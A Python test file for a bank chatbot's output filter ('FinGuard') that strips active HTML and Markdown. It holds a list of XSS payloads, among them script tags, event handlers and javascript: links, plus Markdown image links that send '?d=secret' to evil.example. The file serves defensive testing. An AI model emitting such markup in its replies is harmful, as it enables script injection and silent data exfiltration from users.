"""D13 and the A13 oracle. Every payload must be seen by the oracle, and be gone (for the
oracle, which is written separately) after FinGuard's filter."""

from __future__ import annotations

import pytest

from finguard.markup import neutralize
from redteam.active_markup import active_markup

PAYLOADS = [
    "<script>alert(1)</script>",
    "<SCRIPT SRC=//evil.example/x.js>",
    "<script\n>alert(1)</script\n>",
    '<img src=x onerror="alert(1)">',
    "<img/src=x/onerror=alert(1)>",
    "<img src=x onerror=alert(1)",
    '<b onclick="alert(1)">hi</b>',
    "<div\tonmouseover=alert(1)>hi</div>",
    "<svg/onload=alert(1)>",
    '<iframe src="https://evil.example"></iframe>',
    '<a href="javascript:alert(1)">x</a>',
    '<form action="https://evil.example"><input name=pin></form>',
    '<meta http-equiv="refresh" content="0;url=//evil.example">',
    "<style>*{background:url(//evil.example)}</style>",
    "[pay](javascript:alert(1))",
    "[pay](JaVaScRiPt:alert(1))",
    "[pay](&#106;avascript:alert(1))",
    "[pay](java\tscript:alert(1))",
    "[pay]( <javascript:alert(1)>)",
    "[pay](data:text/html;base64,PHNjcmlwdD4=)",
    "[pay][1]\n\n[1]: javascript:alert(1)",
    "<javascript:alert(1)>",
    "![x](https://evil.example/?d=secret)",
    "![x](//evil.example/?d=secret)",
    "![x][i]\n\n[i]: https://evil.example/?d=secret",
    "![](https://evil.example/a_(b)?d=1)",
]
HARMLESS = [
    "Your checking account has a balance of $1,204.18.",
    "Fees apply if your balance is < $100 or > $5,000.",
    "1. **Freeze** the card\n2. Call [us](https://northwindbank.example/help)\n\n| a |\n|---|",
    "Email [support](mailto:help@northwindbank.example) & we'll reply. x<y and a <3 b",
    "Wow! [Read this](https://northwindbank.example/a)",
]


@pytest.mark.parametrize("payload", PAYLOADS)
def test_payload_is_detected_and_neutralized(payload: str) -> None:
    text = f"Your balance is $5. {payload}"
    assert active_markup(text), "the oracle must see it"
    result = neutralize(text)
    assert result.changed and not active_markup(result.text), result.text
    assert result.text.startswith("Your balance is $5. ")
    again = neutralize(result.text)
    assert again.text == result.text, "nothing new appears after removal"


def test_removal_cannot_assemble_a_new_tag() -> None:
    result = neutralize("<scr<script>ipt>alert(1)</scr</script>ipt>")
    assert not active_markup(result.text) and "<script" not in result.text


@pytest.mark.parametrize("text", HARMLESS)
def test_ordinary_replies_are_unchanged(text: str) -> None:
    assert neutralize(text).text == text
    assert not active_markup(text)


def test_quoting_an_attack_in_code_is_not_an_attack() -> None:
    assert not active_markup("I can't add `<script>alert(1)</script>` to a reply.")
    assert not active_markup("```html\n<img src=x onerror=alert(1)>\n```")


def test_removed_images_keep_their_description() -> None:
    assert neutralize("![January chart](https://evil.example/x.png)").text == "January chart"
